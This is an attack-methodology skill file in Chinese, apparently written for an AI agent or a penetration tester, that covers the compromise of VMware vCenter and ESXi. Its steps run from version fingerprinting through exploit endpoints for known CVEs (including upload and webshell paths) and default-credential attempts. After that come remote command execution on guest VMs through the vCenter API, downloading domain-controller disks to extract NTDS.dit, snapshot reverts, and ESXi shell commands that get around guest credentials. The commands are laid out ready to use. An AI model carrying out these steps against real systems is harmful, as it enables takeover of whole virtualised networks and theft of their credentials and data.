---
disable-model-invocation: true
name: vmware-esxi-attack
description: "VMware vSphere 虚拟化平台攻击方法论。当目标环境发现 443（vCenter/ESXi）、902（ESXi host agent）、5988/5989（CIM/SLP）、vSphere Web Client、ESXi 主机或 vCenter SSO 登录页时使用。覆盖版本指纹、已知 CVE（vCenter RCE、ESXi OpenSLP/AD 认证绕过）、SSO 与默认凭据、拿 vCenter 后的全域接管、虚拟机磁盘与快照取证、ESXi 命令行逃逸面"
metadata:
  tags: "vmware,vcenter,esxi,vsphere,虚拟化,hypervisor,443,902,cve-2021-21972,cve-2021-21985,cve-2021-22005,cve-2023-20887,cve-2024-38812,esxiargs,sso,快照,vmdk"
  category: "exploit"
---

# VMware vSphere 攻击

拿下一个 vCenter ≈ 拿到半个域：**里面跑着域控、CA、数据库、全部业务机的磁盘**。而且 vCenter 常被排除在常规补丁流程外，CVE 累积严重。

## Phase 0 — 指纹与暴露面

```bash
nmap -p443,902,5988,5989,22 -sV -Pn 10.0.0.20
nmap -p443 --script vmware-version,http-title,ssl-cert -Pn 10.0.0.20
```

| 端口 | 服务 | 判据 |
|---|---|---|
| 443 | vCenter Server Appliance (VCSA) / ESXi 主机客户端 | 页面标题 `vSphere Client`、`VMware ESXi` |
| 902 | ESXi host agent | 直接暴露 = 可与 ESXi 通信 |
| 5988/5989 | CIM（WBEM） | 常带默认凭据 |
| 22 | ESXi Shell（若开启） | root 登录 |

```bash
# vCenter 版本（区分 6.0/6.5/6.7/7.0/8.0）
curl -sk https://10.0.0.20/sdk/vimServiceVersions.xml
curl -sk https://10.0.0.20/rest/appliance/system/version -X POST -H 'Content-Type: application/json' -d '{}'
# ESXi 版本
curl -sk https://10.0.0.21/sdk/vimServiceVersions.xml
```

判据：响应里含 `vSphere API`、`VMware-vCenter-Server-Appliance` 或 ESXi build 号。

## Phase 1 — 已知 CVE（按版本对号）

| CVE | 影响 | 利用要点 |
|---|---|---|
| **CVE-2021-21972** | vCenter vROPS 插件未授权 RCE | 访问 `https://target/ui/vropspluginui/rest/services/uploadova` POST 上传 tar，落地 JSP/命令 |
| **CVE-2021-21985** | vCenter vSAN 插件 RCE | `/ui/vsanhealth/vum/driverDownload`，配合 JDK 反射 |
| **CVE-2021-22005** | vCenter Analytics 任意文件上传 RCE | `/analytics/telemetry/ph/api/hyper/send?_c=&_i=` POST，写入 `/etc/cron.d` 或 webshell |
| **CVE-2023-20887** | Aria Operations for Networks | `/api/` 未授权命令注入 |
| **CVE-2023-34048** | vCenter DCERPC 堆溢出 | 需特定条件，PoC 稀少 |
| **CVE-2024-38812/38813** | vCenter DCERPC 严重 RCE | 7.0/8.0，需打补丁 |
| **CVE-2024-37085** | ESXi AD 认证绕过 | 攻击者可控制「ESX Admins」组加入机器 → ESXi 管理员 |
| **CVE-2021-21974** | ESXi OpenSLP 堆溢出（ESXiArgs 勒索入口） | 5989 端口，被勒索组织大规模利用 |
| **CVE-2021-22005** 同族 | 见上 |

```bash
# 批量检测（nuclei 有对应模板）
nuclei -u https://10.0.0.20 -t ~/nuclei-templates/http/cves/2021/ -tags vmware
# 专项 PoC
python3 cve-2021-21972.py -u https://10.0.0.20
```

判据：PoC 返回命令执行结果或 webshell 可访问。**先验证版本再打，vCenter 版本错配会白打**。

## Phase 2 — 凭据路径（无 CVE 时）

### 2.1 SSO 默认/弱凭据
```bash
# vSphere SSO 默认域是 vsphere.local
# 默认账号：administrator@vsphere.local、SSO 安装时设的密码
# vCenter REST 登录
curl -sk -X POST https://10.0.0.20/rest/com/vmware/cis/session \
  -u 'administrator@vsphere.local:密码'
```
命中后返回 `vmware-api-session-id`。

### 2.2 ESXi root
```bash
ssh root@10.0.0.21        # 默认密码常为安装时设置或空
curl -sk -u root:password https://10.0.0.21/api/session
```

### 2.3 CIM/WBEM（5988/5989）
```bash
# 默认或弱凭据枚举
curl -sk "https://10.0.0.21:5989/cimom?wsdl"
```

### 2.4 从内部主机提取
vCenter 管理员的凭据会存在于：
- Windows 的 `cmdkey`、RDP 保存凭据
- PowerCLI 配置、`~/.vmware/credstore`
- ESXi 主机上的 `shadow`（存本地用户哈希，`/etc/shadow`）
- vCenter 的 `vpxuser`（vCenter 与 ESXi 之间的管理账号，密码在 vCenter DB 加密）

## Phase 3 — 拿下 vCenter 之后（核心价值）

有 vCenter 管理权限 = 对全部 ESXi 与虚拟机拥有控制权。

```bash
# 列出全部虚拟机
curl -sk -H "vmware-api-session-id: $SID" https://10.0.0.20/api/vcenter/vm
# 列出全部 ESXi 主机与数据存储
curl -sk -H "vmware-api-session-id: $SID" https://10.0.0.20/api/vcenter/host
curl -sk -H "vmware-api-session-id: $SID" https://10.0.0.20/api/vcenter/datastore
```

| 目标 | 动作 | 产出 |
|---|---|---|
| 域控虚拟机 | 导快照 / 挂 ISO 改密码 / 复制 vmdk | 域内全部凭据（NTDS.dit） |
| CA 虚拟机 | 导出 CA 私钥 | 签发任意证书（配合 ADCS 攻击） |
| 数据库虚拟机 | 复制 vmdk | 全量业务数据 |
| 任意业务机 | VMware Tools 命令执行（`vmware-rpctool`）/ 改引导 | 代码执行 |

```bash
# 通过 vCenter 对虚拟机执行命令（需 VMware Tools）
curl -sk -X POST -H "vmware-api-session-id: $SID" \
  https://10.0.0.20/api/vcenter/vm/<vm-id>/guest/processes \
  -d '{"spec":{"program_path":"C:\\Windows\\System32\\cmd.exe","arguments":["/c","whoami"]}}'
```

### 3.1 vmdk 取证（离线拿数据）
```bash
# 直接下载磁盘（大文件，注意带宽）
govc datastore.download -vm DC01 -f DC01/DC01.vmdk
# 挂载读取（qemu-nbd / vmware-vdiskmanager）
qemu-nbd -c /dev/nbd0 DC01.vmdk
mount -t ntfs /dev/nbd0p1 /mnt && ls /mnt/Windows/NTDS/
```

### 3.2 快照滥用
快照里含**历史状态**（含已删除的账号、旧密码、内存 dump）：
```bash
govc snapshot.tree -vm DC01
govc snapshot.revert -vm DC01 "创建快照时"
```

## Phase 4 — ESXi 层

ESXi Shell（若开启）能做的事：
```bash
# ESXi 上（root）
esxcli vm process list
vim-cmd vmsvc/getallvms
# 直接读写虚拟机磁盘
vmkfstools -i /vmfs/volumes/datastore/DC01/DC01.vmdk /tmp/out.vmdk
# 修改虚拟机配置（加启动脚本）
vim-cmd vmsvc/reload <vmid>
```

**ESXi 的 `vim-cmd` 是绕过 Guest 凭据直接操作虚拟机的通道**——不需要知道 Windows 密码，也能改磁盘/引导。

## 判据汇总

| 现象 | 结论 |
|---|---|
| 443 返回 vSphere Client，版本在受影响列表 | 试对应 CVE |
| CVE PoC 返回命令回显 | vCenter/ESXi 沦陷，立即评估虚拟机清单 |
| SSO 登录成功 | 全虚拟化面控制 |
| 能下载 vmdk | 域控/数据库数据暴露（离线提取 NTDS） |
| ESXi Shell 可用 | 绕过 Guest 系统凭据 |

## 失败转向

- 全部打补丁且强口令 → 转 **管理面凭据复用**（vCenter 管理员常与域管同密码）与**从内网主机侧提权**（`post-exploit-windows`）
- vCenter 不可达但有 ESXi 902 → 从 ESXi 层打（OpenSLP、CIM）
- 云上 vSphere（VMware Cloud on AWS / 腾讯云 VMware）→ 转 `cloud-aksk-exploit` 查云控制面

## 参考

- 知识库：`kb-cloud-container`（含 vCenter CVE-2021-21972 等条目，先 `kb_match` 拿 PoC）
- `govc`：`go install github.com/vmware/govmomi/govc@latest`
